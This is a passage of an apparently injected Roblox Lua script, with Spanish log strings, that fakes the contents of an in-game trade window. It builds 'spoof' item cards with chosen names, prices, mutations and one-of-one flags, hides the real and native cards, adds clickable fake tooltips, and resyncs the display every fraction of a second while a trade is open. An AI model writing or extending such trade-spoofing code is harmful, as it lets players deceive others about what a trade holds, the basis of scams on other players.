            if not okAll then
                LogOnce("_errorLog", "no se pudieron crear todas las tarjetas spoof")
            end
            local names = {}
            for i, it in ipairs(items) do
                names[#names + 1] = tostring(it.name) .. (it.oneOfOne and "[1OF1]" or "")
            end
            local cardCount = 0
            for _ in pairs(spoof.cards or {}) do cardCount = cardCount + 1 end
            LogOnce("_modeLog", "tarjetas spoof=" .. tostring(cardCount) .. "/" .. tostring(#items)
                .. " en " .. container:GetFullName() .. " realesOcultas=" .. tostring(#realCards)
                .. " nativosOcultos=" .. tostring(next(hiddenNative) ~= nil))
            LogOnce("_targetLog", "lista spoof: " .. table.concat(names, ", "))
            local scanSig = "spoof|" .. tostring(cardCount) .. "|" .. table.concat(names, ";")
            if EXT._lastScanSig ~= scanSig then
                EXT._lastScanSig = scanSig
                DebugEvent("Other spoof x" .. tostring(cardCount) .. ": " .. table.concat(names, ", "))
            end
        else
            local hasVisual = next(spoof.cards or {}) ~= nil or spoof.ownedContainer ~= nil
                or next(hiddenReal) ~= nil or next(hiddenNative) ~= nil or tip.boundCard ~= nil
            if hasVisual then CleanupVisuals() end
            if not EXT.active then
                EXT._treeDumped = nil
                EXT._lastScanSig = nil
                EXT._noOtherLogged = nil
                EXT._modeLog = nil
                EXT._targetLog = nil
                EXT._cardLog = nil
                EXT._errorLog = nil
                EXT._lastHiddenLog = nil
                EXT._metaDumped = nil
                EXT._hoverProbes = nil
                UnhookInner()
            end
        end
    end

    local function NormalizeItemList(rawList)
        local out = {}
        if type(rawList) ~= "table" then return out end
        for _, raw in ipairs(rawList) do
            if #out >= 10 then break end
            local name, price, mutation, traits, oneOfOne
            if type(raw) == "table" then
                name = raw.brainrot or raw.name
                price = raw.price
                mutation = raw.mutation
                traits = raw.traits
                oneOfOne = raw.oneOfOne == true or raw.one_of_one == true
            elseif type(raw) == "string" then
                name = raw
            end
            if type(name) == "string" and name ~= "" then
                local v = NormalizeVisual(name, price, mutation, traits, oneOfOne)
                if v.name ~= "" then out[#out + 1] = v end
            end
        end
        return out
    end

    local function ApplyItemsList(rawList, source)
        local normalized = NormalizeItemList(rawList)
        EXT.items = normalized
        EXT.visual = normalized[1] or { name = "", price = "", mutation = "", traits = {}, oneOfOne = false }
        EXT.active = #normalized > 0
        EXT._lastScanSig = nil
        EXT._modeLog = nil
        EXT._targetLog = nil
        EXT._cardLog = nil
        EXT._errorLog = nil
        EXT._noOtherLogged = nil
        local names = {}
        for i, it in ipairs(normalized) do
            names[i] = tostring(it.name) .. (it.oneOfOne and "{1OF1}" or "")
        end
        DebugEvent(tostring(source or "show") .. " n=" .. tostring(#normalized) .. " " .. table.concat(names, ", "))
        if EXT.active then
            for _, it in ipairs(normalized) do ProbeTooltipData(it) end
            RefreshTooltipContent()
            TriggerSync()
        else
            CleanupVisuals()
        end
    end

    function EXT.show(name, price, mutation, traits, oneOfOne)
        ApplyItemsList({ { brainrot = name, price = price, mutation = mutation, traits = traits, oneOfOne = oneOfOne } }, "show")
    end

    function EXT.show_list(list)
        ApplyItemsList(list, "show_list")
    end

    function EXT.apply(name, price, mutation, traits, oneOfOne)
        ApplyItemsList({ { brainrot = name, price = price, mutation = mutation, traits = traits, oneOfOne = oneOfOne } }, "apply")
    end

    function EXT.apply_list(list)
        ApplyItemsList(list, "apply_list")
    end

    function EXT.hide()
        EXT.active = false
        EXT.items = {}
        EXT.visual = { name = "", price = "", mutation = "", traits = {}, oneOfOne = false }
        EXT._treeDumped = nil
        EXT._lastScanSig = nil
        EXT._noOtherLogged = nil
        EXT._modeLog = nil
        EXT._targetLog = nil
        EXT._cardLog = nil
        EXT._errorLog = nil
        EXT._lastHiddenLog = nil
        EXT._metaDumped = nil
        EXT._hoverProbes = nil
        DebugEvent("hide")
        CleanupVisuals()
    end

    function EXT.isOpen()
        local sg, inner = FindTradeRoot()
        return TradeVisible(sg, inner)
    end

    pcall(function()
        LocalPlayer:GetAttributeChangedSignal("IsTrading"):Connect(function()
            if EXT.active then
                TriggerSync()
                task.delay(0.35, function()
                    if EXT.active then TriggerSync() end
                end)
            else
                CleanupVisuals()
            end
        end)
    end)

    pcall(function()
        UserInputService.InputBegan:Connect(function(input, processed)
            if processed then return end
            local isClick = input.UserInputType == Enum.UserInputType.MouseButton1
                or input.UserInputType == Enum.UserInputType.Touch
            if not isClick then return end
            local card = nil
            local okM, mousePos = pcall(function() return UserInputService:GetMouseLocation() end)
            if okM then card = SpoofCardAt(mousePos) end
            if not card then
                local okP, pos = pcall(function()
                    if input.Position then return Vector2.new(input.Position.X, input.Position.Y) end
                    return nil
                end)
                if okP and pos then card = SpoofCardAt(pos) end
            end
            if card then
                if tip.boundCard ~= card then
                    tip.boundCard = card
                    tip.pinned = false
                    tip.sig = nil
                end
                tip.hideToken = tip.hideToken + 1
                tip.hovering = true
                tip.pinned = not tip.pinned
                if tip.pinned then
                    ShowTooltip()
                else
                    HideTooltip(true)
                end
            elseif tip.pinned then
                HideTooltip(true)
            end
        end)
    end)

    pcall(function()
        RunService.RenderStepped:Connect(function()
            if tip.gui and tip.gui.Enabled then
                UpdateTooltipPosition()
            end
        end)
    end)

    RunModuleDiagnostics()

    task.spawn(function()
        task.wait(0.25)
        while true do
            task.wait(0.2)
            if EXT.active then
                pcall(SyncNow)
            end
        end
    end)
end)()
